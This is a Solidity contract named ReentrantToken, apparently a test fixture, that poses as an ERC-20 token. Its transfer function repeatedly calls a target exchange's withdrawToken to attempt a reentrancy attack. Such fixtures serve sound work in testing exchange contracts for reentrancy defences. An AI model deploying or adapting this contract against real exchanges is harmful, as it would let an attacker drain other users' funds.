//SPDX-License-Identifier: Unlicense
pragma solidity ^0.8.0;

// Malicious token that attempts reentrancy on withdrawToken
interface IExchange {
    function withdrawToken(address _token, uint256 _amount) external;
}

contract ReentrantToken {
    string public name = "Reentrant";
    string public symbol = "REENT";
    uint256 public decimals = 18;
    uint256 public totalSupply;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    IExchange public targetExchange;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(uint256 _totalSupply) {
        totalSupply = _totalSupply * (10**decimals);
        balanceOf[msg.sender] = totalSupply;
    }

    function setAttack(address _exchange, uint256 _amount, uint256 _maxAttacks) external {
        targetExchange = IExchange(_exchange);
        attackAmount = _amount;
        maxAttacks = _maxAttacks;
        attackCount = 0;
    }

    function transfer(address _to, uint256 _value) public returns (bool) {
        require(balanceOf[msg.sender] >= _value);
        balanceOf[msg.sender] -= _value;
        balanceOf[_to] += _value;

        // Attempt reentrancy when exchange transfers tokens back during withdraw
        if (address(targetExchange) != address(0) && attackCount < maxAttacks) {
            attackCount++;
            targetExchange.withdrawToken(address(this), attackAmount);
        }

        emit Transfer(msg.sender, _to, _value);
        return true;
    }

    function approve(address _spender, uint256 _value) public returns (bool) {
        allowance[msg.sender][_spender] = _value;
        emit Approval(msg.sender, _spender, _value);
        return true;
    }

    function transferFrom(address _from, address _to, uint256 _value) public returns (bool) {
        require(_value <= balanceOf[_from]);
        require(_value <= allowance[_from][msg.sender]);
        allowance[_from][msg.sender] -= _value;
        balanceOf[_from] -= _value;
        balanceOf[_to] += _value;
        emit Transfer(_from, _to, _value);
        return true;
    }
}
